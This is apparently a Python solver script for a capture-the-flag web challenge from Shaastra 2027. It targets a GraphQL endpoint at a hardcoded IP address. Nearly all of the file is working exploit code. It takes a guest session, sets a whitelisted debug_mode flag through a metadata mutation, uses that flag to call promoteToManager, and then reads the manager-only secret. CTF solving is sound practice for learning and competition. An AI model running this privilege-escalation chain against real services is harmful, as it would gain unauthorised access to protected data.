#!/usr/bin/env python3
"""Aetherion Dynamics (web) solver - Shaastra 2027 Round 2.

Site: http://34.100.195.217:8083 (Flask/Werkzeug). Landing page is static, but
/graphql is exposed (GraphiQL-style schema discoverable via introspection).

Schema (key bits):
  Query.me / companySecret (Managers only) / debugSqlQuery / internalLogViewer / adminPanelConfig
  Mutation.updateMetadata(metadataJson!) / promoteToManager / resetPassword / uploadAvatar / legacyLogin

Auth model (from responses): guest gets EMPLOYEE session cookie; companySecret
requires MANAGER role. promoteToManager requires "Manager or in Debug Mode".
updateMetadata whitelists keys theme, notifications, debug_mode and stores the
JSON into session metadata. After setting debug_mode=true, promoteToManager
succeeds and elevates role -> companySecret returns the flag.
"""
import json, requests

BASE = "http://34.100.195.217:8083/graphql"

def gql(s, query, variables=None):
    r = s.post(BASE, json={"query": query, "variables": variables or {}})
    r.raise_for_status()
    return r.json()

def solve():
    s = requests.Session()
    # establish guest session cookie
    s.get("http://34.100.195.217:8083/")
    print(gql(s, "{ me }"))
    # enable debug mode via metadata merge (allowed key)
    print(gql(s, 'mutation { updateMetadata(metadataJson:"{\\"theme\\":\\"dark\\",\\"debug_mode\\":true}") { ok } }'))
    # promote using debug mode
    print(gql(s, "mutation { promoteToManager { newRole } }"))
    # read secret as MANAGER
    res = gql(s, "{ me companySecret }")
    print(json.dumps(res, indent=2))
    return res["data"]["companySecret"]

if __name__ == "__main__":
    print("FLAG:", solve())
